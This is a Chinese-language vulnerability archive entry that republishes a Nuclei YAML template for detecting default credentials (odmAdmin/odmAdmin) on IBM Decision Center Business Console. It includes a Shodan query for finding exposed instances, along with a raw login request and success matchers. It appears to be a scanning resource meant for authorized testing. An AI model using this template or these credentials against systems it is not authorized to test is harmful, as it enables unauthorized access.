---
title: 'ibm-dcbc-default-login: IBM Decision Center Business Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IBM Decision Center Business Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcbc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/on0TyL1r7mxy_4rCMMidL0VYxu_1RGThDVcy3aSuDHwdZWnmP8uR2rN5IFOuATlLxRkrIp4d6CF-EbEyeW_ZXekOC_MPfxccp9m42UF5FgVMo4C0bC9ijd-0H5wi
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcbc-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcbc-default-login.yaml
- https://s4e.io/tools/ibm-decision-center-business-console-default-login-scanner
- https://www.ibm.com/docs/en/odm/9.0.0?topic=center-opening-decision-business-console
- https://www.ibm.com/docs/en/odm/9.0.0?topic=registries-task-3-importing-decision-center-database
---

# ibm-dcbc-default-login: IBM Decision Center Business Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/on0TyL1r7mxy_4rCMMidL0VYxu_1RGThDVcy3aSuDHwdZWnmP8uR2rN5IFOuATlLxRkrIp4d6CF-EbEyeW_ZXekOC_MPfxccp9m42UF5FgVMo4C0bC9ijd-0H5wi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM Decision Center Business Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ibm-dcbc-default-login

info:
  name: IBM Decision Center Business Console - Default Login
  author: DhiyaneshDK
  severity: high
  reference:
    - https://www.ibm.com/docs/en/odm/8.0.1?topic=users-tutorial-getting-started-decision-center-business-console
  metadata:
    verified: true
    max-request: 1
    shodan-query: "title=\"Decision Center | Business Console\""
  tags: ibm,default-login,decision-center,vuln

http:
  - raw:
      - |
        POST /decisioncenter/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{username}}&j_password={{password}}

    host-redirects: true
    max-redirects: 3

    attack: pitchfork
    payloads:
      username:
        - odmAdmin
      password:
        - odmAdmin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "userName: 'odmAdmin'"
          - "Log out"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022008310816e83388beba75c90fec32b5cd5426117b32850290fc6e599fc9f5c1ca02210093dfd59eb35bd4898daeb6c0615c69077a2cee1a6a795eaf3982d99407c72ad0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-dcbc-default-login-ibm-decision-center-business-console-default-login.yaml`](../../pocs/2025/2025_ibm-dcbc-default-login-ibm-decision-center-business-console-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcbc-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/ibm-dcbc-default-login.yaml
- https://s4e.io/tools/ibm-decision-center-business-console-default-login-scanner
- https://www.ibm.com/docs/en/odm/9.0.0?topic=center-opening-decision-business-console
- https://www.ibm.com/docs/en/odm/9.0.0?topic=registries-task-3-importing-decision-center-database
